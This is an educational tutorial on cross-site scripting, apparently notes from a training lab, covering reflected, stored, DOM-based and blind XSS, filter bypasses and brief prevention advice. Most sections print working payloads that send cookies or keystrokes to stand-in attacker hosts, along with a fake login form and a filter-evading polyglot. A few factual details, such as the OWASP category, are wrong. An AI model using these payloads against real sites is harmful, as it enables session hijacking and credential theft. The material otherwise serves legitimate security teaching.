# **1. Introduction to Cross-Site Scripting (XSS)**

## **📌 1.1 Prerequisites**

To fully understand XSS, you should have:  
✔ **Basic JavaScript knowledge** (not mandatory but helpful).  
✔ **Understanding of Client-Server requests and responses** (HTTP requests, headers, cookies).

---

## **📌 1.2 What is XSS?**

Cross-Site Scripting (XSS) is a **web security vulnerability** that allows an attacker to inject **malicious JavaScript** into a web page, which then gets executed in another user's browser.

🔹 **XSS falls under the category of injection attacks.**  
🔹 **XSS is dangerous because it can steal session tokens, modify content, or even take over user accounts.**

---

## **📌 1.3 XSS in the Real World**

Cross-Site Scripting is one of the most common web vulnerabilities. Here are some **real-world examples** of XSS exploits that were reported and rewarded in **bug bounty programs**:

|🏢 **Platform**|💰 **Bounty Reward**|🔍 **Vulnerability**|
|---|---|---|
|**Shopify**|Unspecified|XSS exploit affecting merchant dashboards|
|**Steam Chat**|$7,500|XSS vulnerability allowing code execution in messages|
|**HackerOne**|$2,500|XSS in the HackerOne security platform|
|**Infogram**|Unspecified|Persistent XSS attack via embedded widgets|

🚀 These cases prove that XSS can be found in **even the biggest platforms** and is a **highly rewarded vulnerability** in **bug bounty programs**.

---

## **📌 1.4 Why is XSS Dangerous?**

A successful XSS attack can:  
✔ **Steal cookies and session tokens**, leading to **account takeover (ATO)**.  
✔ **Modify website content**, injecting fake login forms or phishing elements.  
✔ **Deface websites** by injecting malicious scripts or images.  
✔ **Perform keylogging** to capture user keystrokes.  
✔ **Redirect users to malicious sites** or perform **automated actions**.

---

## **📌 1.5 Common XSS Attack Vectors**

🔹 **User input fields (Forms, search bars, comments, etc.)**  
🔹 **URL parameters** (Query strings that reflect user input)  
🔹 **Stored database values** (User profiles, comments, etc.)  
🔹 **Headers (Referer, User-Agent, etc.)**  
🔹 **JavaScript-controlled elements (DOM-based XSS)**

---

## **📌 1.6 XSS in OWASP Top 10**

XSS is categorized under **A07:2021 - Identification and Authentication Failures** in the **OWASP Top 10**. It has been a major web vulnerability **since OWASP's first report** and continues to be a significant risk.

---

💡 **In the next section, we will explore the different types of XSS attacks and their exploitation methods!**

---
# **2. XSS Payloads: Crafting the Attack**

## **📌 2.1 What is an XSS Payload?**

In **Cross-Site Scripting (XSS)**, a **payload** is the **JavaScript code** that an attacker injects into a web page to execute malicious actions in a victim's browser.

There are **two key parts** to an XSS payload:  
✔ **Intention** → The purpose of the attack (e.g., stealing cookies, keylogging).  
✔ **Modification** → Adjustments made to the payload to bypass security measures.

---

## **📌 2.2 Common XSS Payload Intentions**

### **🔹 1. Proof of Concept (PoC) XSS**

A simple **alert box** is used to confirm the presence of an XSS vulnerability.

```html
<script>alert('XSS');</script>
```

📌 **Use Case:** Demonstrating the presence of an XSS vulnerability in a penetration test.

---

### **🔹 2. Session Stealing (Cookie Theft)**

This payload **steals session cookies** and sends them to the attacker's server.

```html
<script>fetch('https://hacker.thm/steal?cookie=' + btoa(document.cookie));</script>
```

📌 **Impact:**  
✔ Allows an attacker to **hijack the victim’s session**.  
✔ The attacker can **bypass authentication** and gain access to the victim’s account.

---

### **🔹 3. Keylogger Attack**

This script **captures keystrokes** and sends them to an external server.

```html
<script>document.onkeypress = function(e) { fetch('https://hacker.thm/log?key=' + btoa(e.key) );}</script>
```

📌 **Impact:**  
✔ Captures **passwords, credit card details, and sensitive data** entered by the user.  
✔ Can be injected into **login pages, banking sites, or internal portals**.

---

### **🔹 4. Business Logic Manipulation**

This payload **alters user account settings** via JavaScript function calls.

```html
<script>user.changeEmail('attacker@hacker.thm');</script>
```

📌 **Impact:**  
✔ Allows attackers to **change the victim’s email** for account takeover.  
✔ Could be used to trigger **automatic actions** on the victim’s behalf.

---

## **📌 2.3 Why Do XSS Payloads Require Modifications?**

Not all websites will accept **standard JavaScript injection**. To **bypass filters and restrictions**, attackers must:  
✔ **Encode characters** (e.g., use URL encoding or Hex encoding).  
✔ **Obfuscate the payload** (e.g., use string concatenation, eval functions).  
✔ **Use event handlers** (e.g., `<img src=x onerror=alert(1)>`).

🔜 **Next, we will explore the different types of XSS vulnerabilities and their exploitation techniques!**

---
# **3. Reflected XSS (RXSS)**

---

## **📌 3.1 What is Reflected XSS?**

**Reflected XSS** occurs when **user input** (e.g., from a URL parameter) is immediately **included in the webpage source** without proper **sanitization or escaping**.

🔹 **Characteristics:**  
✔ **User input is reflected** in the response.  
✔ **Payload is executed instantly** when the victim visits the malicious URL.  
✔ **No persistence** → The payload does not stay on the site (unlike Stored XSS).

---

## **📌 3.2 Example Scenario: Error Messages with Reflected Input**

A website with a **search box** or an **error message handler** might be vulnerable.

### **Example: URL with Error Parameter**

```
https://example.com/login?error=Invalid%20Credentials
```

If the website **does not properly sanitize input**, an attacker can inject a **malicious JavaScript payload**:

```
https://example.com/login?error=<script>alert('XSS')</script>
```

✅ If the website **reflects the "error" parameter directly in the HTML**:

```html
<p>Login failed: <script>alert('XSS')</script></p>
```

💥 The browser **executes** the injected script, triggering an **XSS attack**.

---

## **📌 3.3 Potential Impact of Reflected XSS**

Reflected XSS can be **exploited in multiple ways**, depending on the attacker’s intent.

### **🔹 1. Phishing & Social Engineering**

An attacker **sends a malicious link** to a victim via:  
✔ Emails  
✔ Fake login pages  
✔ Social media messages

### **🔹 2. Session Hijacking (Stealing Cookies)**

An attacker **extracts the victim's cookies** and sends them to an external server:

```html
<script>fetch('https://evil.com/steal?cookie=' + document.cookie);</script>
```

⚠️ **Impact:** The attacker can **impersonate the victim** and access their accounts.

### **🔹 3. Keylogging (Capturing Keystrokes)**

An attacker **records everything** the victim types on a vulnerable page:

```html
<script>document.onkeypress = function(e) { fetch('https://evil.com/keylog?key=' + e.key); }</script>
```

⚠️ **Impact:** The attacker can **steal passwords, messages, and other sensitive data**.

---

## **📌 3.4 How to Test for Reflected XSS**

To detect Reflected XSS vulnerabilities, **test different input locations** in a web application:

✔ **URL Query Parameters:**

```
https://example.com/search?q=<script>alert(1)</script>
```

✔ **File Path Manipulation:**

```
https://example.com/<script>alert(1)</script>
```

✔ **HTTP Headers (Less Common):**

- `User-Agent`, `Referer`, `Host` headers can sometimes be exploited.

---

## **📌 3.5 Practical Example: Testing for Reflected XSS**

🔹 **Step 1:** Identify a parameter in the URL that reflects user input in the page.  
🔹 **Step 2:** Inject a simple XSS test payload:

```html
<script>alert('XSS');</script>
```

🔹 **Step 3:** If the alert box appears, **the site is vulnerable**.

✅ **Next, we will explore techniques to bypass XSS filters and evade detection.**

---
# **4. Stored XSS (Persistent XSS)**

---

## **📌 4.1 What is Stored XSS?**

**Stored XSS**, also known as **Persistent XSS**, occurs when **user-supplied input is stored** (e.g., in a **database, log file, or comment section**) and later **executed when other users visit the page**.

🔹 **Characteristics:**  
✔ The **malicious script is stored** permanently on the server.  
✔ It is **executed whenever a user loads the affected page**.  
✔ **More dangerous** than Reflected XSS because it can affect **multiple users**.

---

## **📌 4.2 Example Scenario: Blog Comment Injection**

A blog allows users to post comments. If **input validation is missing**, an attacker can **inject malicious JavaScript** into a comment field:

### **📝 Malicious Comment Input**

```html
<script>fetch('https://evil.com/steal?cookie=' + document.cookie);</script>
```

✅ The comment is **stored in the database**.  
✅ Every time a **user visits the blog post**, the script executes.  
✅ The attacker **steals session cookies** of visitors.

### **Example of an Insecure Web Application**

```php
<?php
  $comment = $_POST['comment'];
  $db->query("INSERT INTO comments (text) VALUES ('$comment')");
  echo "<p>$comment</p>";
?>
```

🚨 **Risk:** If there is **no input sanitization**, an attacker can inject JavaScript that **executes on every user’s browser**.

---

## **📌 4.3 Potential Impact of Stored XSS**

Stored XSS can be **exploited for various attacks**, depending on the attacker’s intent.

### **🔹 1. Session Hijacking (Stealing Cookies)**

Attacker injects JavaScript to **steal users' session tokens**:

```html
<script>fetch('https://evil.com/steal?cookie=' + document.cookie);</script>
```

⚠️ **Impact:** Attacker can **hijack users' sessions** and log in as them.

### **🔹 2. Defacement (Website Alteration)**

Attacker **injects JavaScript** that **modifies webpage content**:

```html
<script>document.body.innerHTML = "Hacked by Attacker";</script>
```

⚠️ **Impact:** Website content is **defaced**, damaging reputation.

### **🔹 3. Phishing & Malware Distribution**

Attacker **redirects users** to a fake login page:

```html
<script>window.location.href='https://phishing-site.com';</script>
```

⚠️ **Impact:** Users **unknowingly enter credentials** into a fake site.

### **🔹 4. Keystroke Logging**

Attacker **captures everything typed** in input fields:

```html
<script>
document.onkeypress = function(e) { 
  fetch('https://evil.com/log?key=' + e.key);
}
</script>
```

⚠️ **Impact:** Attacker can **steal usernames, passwords, and messages**.

---

## **📌 4.4 How to Test for Stored XSS**

To detect Stored XSS vulnerabilities, **test various input fields** where user input is stored and displayed later:

✔ **Comment Sections**  
✔ **User Profile Fields**  
✔ **Forum Posts**  
✔ **Database-driven Web Listings**  
✔ **Logging Systems (e.g., error logs that are displayed in admin panels)**

### **🔍 Step-by-Step Testing**

1️⃣ **Find an input field** (e.g., comment box, profile update form).  
2️⃣ **Inject a simple XSS payload**:

```html
<script>alert('XSS');</script>
```

3️⃣ **Check if the payload is executed** after refreshing the page.  
4️⃣ **If executed, the site is vulnerable** to Stored XSS.

---

## **📌 4.5 Bypassing Client-Side Validation**

Developers sometimes **restrict certain inputs** using **JavaScript validation** (e.g., blocking `<script>` tags).  
❌ **Client-side validation is easily bypassed** by sending the payload **directly to the server** using Burp Suite or modifying HTTP requests.

### **Bypassing Client-side Validation**

Example: Website only allows **numeric values** in a form field.

```
<form>
  <input type="text" name="age" pattern="[0-9]+">
</form>
```

🔹 **Bypass:**  
1️⃣ **Intercept request** with Burp Suite.  
2️⃣ **Modify "age" field to inject JavaScript**:

```
age=<script>alert('XSS')</script>
```

3️⃣ **Send the modified request** to the server.

✅ **If stored and executed, Stored XSS is confirmed.**

---

## **📌 4.6 Stored XSS vs. Reflected XSS**

|Feature|Stored XSS 🗄️|Reflected XSS 🔄|
|---|---|---|
|**Persistence**|Persistent (Stored in DB)|Non-persistent (Executed once)|
|**Affects**|Multiple users|Single user per attack|
|**Injection Point**|Input fields (comments, profiles)|URL parameters, search bars|
|**Exploitation**|Requires user interaction|Requires a malicious link|

✅ **Next, we will explore how attackers evade XSS filters using obfuscation techniques.**

---
# **5. DOM-Based XSS (Client-Side XSS)**

---

## **📌 5.1 What is the DOM?**

The **Document Object Model (DOM)** is a **tree-like representation** of an HTML document that **JavaScript can manipulate dynamically**. The DOM allows scripts to modify a webpage’s structure, style, and content.

🔹 **Key DOM Components:**

- `document`: Represents the entire HTML document.
- `window`: Represents the browser window.
- `document.getElementById("id")`: Selects an element by its ID.
- `document.write()`: Writes content to the webpage.
- `window.location`: Stores the current URL.

---

## **📌 5.2 What is DOM-Based XSS?**

**DOM-Based XSS** is a **client-side** attack where malicious JavaScript executes **in the browser** by **manipulating the DOM**. Unlike **Stored XSS** or **Reflected XSS**, **no data is sent to the server**.

### **🔹 How It Works**

1️⃣ The attacker **modifies the URL or input field**.  
2️⃣ The website **uses JavaScript to read and display the input without sanitization**.  
3️⃣ The browser **executes the malicious JavaScript** injected into the DOM.

---

## **📌 5.3 Example Scenario: URL Manipulation**

### **📝 Example: JavaScript Reading from `window.location.hash`**

A web application uses **JavaScript** to **update page content based on the URL hash** (`#` fragment):

```html
<script>
    document.getElementById("message").innerHTML = window.location.hash.substring(1);
</script>
<p id="message">Welcome!</p>
```

✅ If a user visits:

```
https://website.com/#Hello
```

📌 **Output:**

```html
<p id="message">Hello</p>
```

🚨 **Vulnerability:**  
The script **directly writes** unvalidated input to the page. An attacker can modify the URL:

```
https://website.com/#<script>alert('XSS')</script>
```

📌 **Malicious Output (Executed in Browser):**

```html
<p id="message"><script>alert('XSS')</script></p>
```

🔥 The browser **executes the injected JavaScript**, triggering an XSS attack.

---

## **📌 5.4 Potential Impact of DOM-Based XSS**

### **🔹 1. Session Hijacking**

Malicious script can **steal session cookies**:

```js
<script>fetch('https://evil.com/steal?cookie=' + document.cookie);</script>
```

⚠️ **Impact:** Attacker **logs in as the victim**.

### **🔹 2. Fake Login Forms (Phishing)**

Attackers **inject a fake login form** to steal credentials:

```js
<script>
document.body.innerHTML = '<form action="https://evil.com"><input type="text" name="username"><input type="password" name="password"><input type="submit"></form>';
</script>
```

⚠️ **Impact:** Victims **enter passwords into the attacker’s fake form**.

### **🔹 3. Redirecting Users**

Redirect users to a malicious site:

```js
<script>window.location.href='https://evil.com';</script>
```

⚠️ **Impact:** Victims unknowingly visit a **phishing or malware** site.

---

## **📌 5.5 How to Detect DOM-Based XSS**

### **🔍 Key JavaScript Functions to Inspect**

Look for **unsanitized** JavaScript functions that accept user input:

|**Function**|**Risk**|
|---|---|
|`document.write()`|High|
|`document.writeln()`|High|
|`element.innerHTML`|High|
|`eval()`|Critical|
|`setTimeout()` / `setInterval()`|High|
|`window.location`|High|
|`document.URL` / `document.referrer`|High|

---

## **📌 5.6 Example: Detecting XSS in JavaScript Code**

Consider this **vulnerable script**:

```js
document.getElementById("message").innerHTML = window.location.search.substring(1);
```

**What makes it vulnerable?**  
✔ **Reads user input** from the URL.  
✔ **Directly writes** it into `innerHTML`.  
✔ **No validation** or escaping of characters.

### **🔍 How to Exploit**

Attacker **sends a crafted URL**:

```
https://website.com/?<script>alert('XSS')</script>
```

🔥 **The JavaScript executes automatically** when the victim opens the URL.

---

## **📌 5.7 How to Prevent DOM-Based XSS**

✔ **Use `textContent` Instead of `innerHTML`**

```js
document.getElementById("message").textContent = window.location.hash.substring(1);
```

✔ **Sanitize User Input**

```js
function sanitize(input) {
    return input.replace(/</g, "&lt;").replace(/>/g, "&gt;");
}
document.getElementById("message").innerHTML = sanitize(window.location.hash.substring(1));
```

✔ **Use Secure JavaScript Libraries**

- **DOMPurify**: Cleans user input to remove XSS.
- **CSP (Content Security Policy)**: Blocks unauthorized JavaScript execution.

---

## **📌 5.8 DOM-Based XSS vs. Other XSS Types**

|**Feature**|**DOM-Based XSS** 🖥️|**Stored XSS** 🗄️|**Reflected XSS** 🔄|
|---|---|---|---|
|**Where It Happens**|Client-side (browser)|Server-side (database)|Server-side (URL parameter)|
|**Triggers**|JavaScript modifies DOM|Page loads stored script|Malicious URL with payload|
|**Exploitation**|Requires user interaction|Affects multiple users|Requires a crafted link|
|**Persistence**|Non-persistent|Persistent|Non-persistent|

✅ **Next, we will explore how attackers bypass XSS filters using encoding, obfuscation, and JavaScript tricks.**

---
# **6. Blind XSS (Persistent, Delayed Execution)**

---

## **📌 6.1 What is Blind XSS?**

**Blind XSS** is similar to **Stored XSS**, but with **one major difference**:  
👉 The attacker **cannot see** the immediate execution of the XSS payload.

Instead, the **malicious script is stored** in the system and executed **later** when **another user (such as an administrator or staff) views it**.

🔹 **How It Works** 1️⃣ The attacker **injects a payload** into a website form (e.g., contact form, feedback form, support ticket).  
2️⃣ The **payload is stored in the database**.  
3️⃣ An **admin or staff** later **views the data** in a **private portal**.  
4️⃣ The **XSS executes silently**, stealing data or performing unauthorized actions.

---

## **📌 6.2 Example Scenario: Exploiting a Staff Portal**

Imagine a **company’s help desk system** where customers submit **support tickets**:

- A customer **fills out a support form**.
- The message **is stored in the database**.
- A **support staff member** later views the message in an **internal admin panel**.

**🚨 Attack Method:** 1️⃣ The attacker submits a **malicious XSS payload** in the support message:

```html
<script>fetch('https://attacker.com/steal?cookie='+document.cookie);</script>
```

2️⃣ The message **is stored** in the system.  
3️⃣ When a **staff member logs in** and views the message, the script **executes automatically**.  
4️⃣ The attacker **receives the admin’s session cookie** and can **hijack the account**.

---

## **📌 6.3 Potential Impact of Blind XSS**

|**Threat**|**Impact**|
|---|---|
|**Session Hijacking**|Steals admin’s authentication cookies.|
|**Internal Network Discovery**|Discovers internal URLs and system info.|
|**Stealing Sensitive Data**|Reads and sends private portal content to an attacker.|
|**Performing Admin Actions**|Creates a backdoor account, deletes logs, modifies settings.|

🚨 **Unlike Reflected XSS, victims do not need to click a malicious link. The attack is automatic!**

---

## **📌 6.4 How to Test for Blind XSS**

Since **attackers cannot see the execution**, **blind XSS payloads must send a callback** to an external server controlled by the attacker.

### **🔹 1. Using an External Logging Server**

One way to **detect Blind XSS execution** is to use a tool like **XSS Hunter Express** or a custom server.

### **🔹 2. Example Payload with Callbacks**

This script **sends a request to an external logging server when executed**:

```html
<script>new Image().src="https://attacker.com/log?data="+document.cookie;</script>
```

📌 **What it does:**  
✔ Captures session cookies.  
✔ Sends data to `attacker.com`.  
✔ Attacker logs information silently.

---

## **📌 6.5 Tools for Blind XSS Detection**

|**Tool**|**Purpose**|
|---|---|
|**XSS Hunter Express**|Automates Blind XSS discovery. Captures URL, cookies, and page content.|
|**Burp Collaborator**|Intercepts and logs HTTP requests from XSS execution.|
|**Custom Payloads**|Attackers can use simple JavaScript to exfiltrate data.|

---

## **📌 6.6 Example: Crafting a Blind XSS Attack**

### **🔹 1. Identifying a Potential Entry Point**

Look for **input fields** that store data for later viewing:

- **Contact forms**
- **Support ticket messages**
- **User profile descriptions**
- **Blog comments**

### **🔹 2. Injecting a Silent Payload**

A **basic XSS payload**:

```html
<script>fetch('https://evil.com/log?cookie='+btoa(document.cookie))</script>
```

A **stealthy XSS payload** using an image tag:

```html
<img src="https://evil.com/log?data="+document.cookie>
```

### **🔹 3. Detecting Execution**

Check if the attacker **receives requests** from the victim’s browser.

---

## **📌 6.7 Preventing Blind XSS**

✔ **Sanitize Input:**  
Remove **JavaScript tags** (`<script>`), events (`onerror`, `onload`), and special characters.  
✔ **Use Output Encoding:**  
Convert user input before displaying:

```html
&lt;script&gt;alert('XSS')&lt;/script&gt;
```

✔ **Enable Content Security Policy (CSP):**  
Block unauthorized scripts:

```html
Content-Security-Policy: default-src 'self'; script-src 'none'
```

---

## **📌 6.8 Blind XSS vs. Other XSS Types**

|**Feature**|**Blind XSS** 🕵️|**Stored XSS** 🗄️|**Reflected XSS** 🔄|
|---|---|---|---|
|**Where It Happens**|Admin panel or logs|Publicly stored in DB|Reflected in URL|
|**When It Executes**|Later (delayed)|When page loads|When clicking a link|
|**Who Is Affected?**|Admins, staff|Users, visitors|Targeted users|
|**Persistence**|Long-term|Persistent|Non-persistent|

✅ **Next, we’ll explore how attackers bypass XSS filters using encoding, obfuscation, and JavaScript tricks.**

---
# **7. XSS Payload Construction & Execution**

---

## **📌 7.1 What is an XSS Payload?**

An **XSS payload** is a **JavaScript snippet** used to exploit **Cross-Site Scripting (XSS) vulnerabilities**.  
It can be designed for:

- **Proof of Concept (PoC):** Showing a JavaScript alert.
- **Session Hijacking:** Stealing cookies and tokens.
- **Defacement:** Altering webpage content.
- **Phishing & Data Theft:** Exfiltrating sensitive information.

---

## **📌 7.2 XSS Payload Levels**

Each XSS scenario **requires a different payload**, depending on how **user input is reflected**.

### **🔹 Level 1: Simple Reflection (HTML)**

#### **Scenario:**

- Input is reflected **directly into the page**.

#### **Payload:**

```html
<script>alert('THM');</script>
```

#### **Why it Works?**

- The script executes **immediately** when the page loads.

---

### **🔹 Level 2: Escaping an Input Attribute**

#### **Scenario:**

- Input is inside an `<input>` **value** attribute.

#### **Payload:**

```html
"><script>alert('THM');</script>
```

#### **Why it Works?**

- The **">** closes the `value=""` attribute.
- Allows script execution **outside of the attribute**.

---

### **🔹 Level 3: Escaping a Textarea Tag**

#### **Scenario:**

- Input is inside a `<textarea>` **tag**.

#### **Payload:**

```html
</textarea><script>alert('THM');</script>
```

#### **Why it Works?**

- `</textarea>` **closes** the `<textarea>` tag.
- The script executes **outside of the tag**.

---

### **🔹 Level 4: Escaping JavaScript Code Execution**

#### **Scenario:**

- Input is **inside a JavaScript function**.

#### **Payload:**

```html
';alert('THM');// 
```

#### **Why it Works?**

- The **'** closes the **current statement**.
- **;** ends the statement.
- **//** **comments out** the rest of the script.

---

### **🔹 Level 5: Bypassing Keyword Filtering**

#### **Scenario:**

- The word **"script"** is **filtered out**.

#### **Payload:**

```html
<sscriptcript>alert('THM');</sscriptcript>
```

#### **Why it Works?**

- **Filter stripping technique**:
    - The filter **removes "script"** from the input.
    - The browser **automatically corrects the malformed tag**.

---

### **🔹 Level 6: Bypassing `< >` Character Filtering**

#### **Scenario:**

- `<` and `>` **are blocked**, preventing traditional `<script>` execution.

#### **Payload:**

```html
/images/cat.jpg" onload="alert('THM');
```

#### **Why it Works?**

- **`onload` event** executes **JavaScript** when the image loads.
- No need for **`<script>`** tags.

---

## **📌 7.3 XSS Polyglots (Universal Payloads)**

**Polyglots** are **advanced payloads** that can bypass multiple filters **at once**.

### **🚀 XSS Polyglot Example:**

```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert('THM') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert('THM')//>\x3e
```

### **Why is this powerful?**

✔ **Bypasses multiple security filters.**  
✔ **Works in different reflection scenarios (HTML, attributes, JavaScript, events).**  
✔ **Triggers execution via `onerror`, `onload`, `<svg>` tags, and JavaScript comments.**

---

## **📌 7.4 XSS Prevention Best Practices**

🔒 **Mitigation Techniques:** ✔ **Escape User Input** (`<` → `&lt;`, `>` → `&gt;`)  
✔ **Use Content Security Policy (CSP)**  
✔ **Validate Input & Whitelist Allowed Characters**  
✔ **Use Secure JavaScript Frameworks (React, Angular)**

---

## **📌 7.5 Summary of XSS Payload Techniques**

|**Scenario**|**Payload**|
|---|---|
|**Basic Reflection**|`<script>alert('THM');</script>`|
|**Escaping an Input Attribute**|`"><script>alert('THM');</script>`|
|**Escaping a Textarea**|`</textarea><script>alert('THM');</script>`|
|**Escaping JavaScript**|`';alert('THM');//`|
|**Bypassing Word Filters**|`<sscriptcript>alert('THM');</sscriptcript>`|
|**Bypassing `< >` Filtering**|`/images/cat.jpg" onload="alert('THM');`|
|**Universal XSS Polyglot**|`jaVasCript:/*-/*`/_`/_'/_"/**/(/_ */onerror=alert('THM') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert('THM')//>\x3e`|

✅ **Next, we will explore how attackers bypass CSP policies using advanced encoding and obfuscation techniques.**